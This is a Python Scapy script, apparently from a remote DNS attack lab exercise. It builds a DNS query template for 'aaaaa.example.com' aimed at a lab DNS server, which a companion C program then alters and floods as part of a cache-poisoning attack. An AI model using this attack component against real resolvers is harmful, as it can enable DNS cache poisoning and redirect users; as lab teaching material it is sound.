#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 远程 DNS 攻击 Task 2：生成 DNS 请求模板 ip_req.bin
-----------------------------------------------------------
用 Scapy 生成一个"查询 aaaaa.example.com"的 IP 包并存成文件，
之后由 C 程序 attack 读入、改掉 aaaaa 这 5 个字符再高速发出。
注意：
  1) qname 前 5 个字符必须是 5 个字母，C 程序靠固定偏移改它；
  2) IP 校验和写 0，让内核在真正发送时重新计算。
运行：python3 gen_dns_request.py
"""
from scapy.all import *

NAME   = "aaaaa.example.com"   # C 程序会覆盖前 5 个字符
SRC_IP = "10.9.0.1"            # 攻击机在 10.9.0.0/24 网段上的地址（VM 的网桥地址）
DST_IP = "10.9.0.53"           # 目标：本地 DNS 服务器

ip  = IP(dst=DST_IP, src=SRC_IP, chksum=0)
udp = UDP(dport=53, sport=50945, chksum=0)

qd  = DNSQR(qname=NAME)
dns = DNS(id=0xAAAA, qr=0, rd=1,
          qdcount=1, ancount=0, nscount=0, arcount=0, qd=qd)

pkt = ip / udp / dns
with open("ip_req.bin", "wb") as f:
    f.write(bytes(pkt))

print("[+] ip_req.bin 已生成，共 %d 字节" % len(bytes(pkt)))
pkt.show()
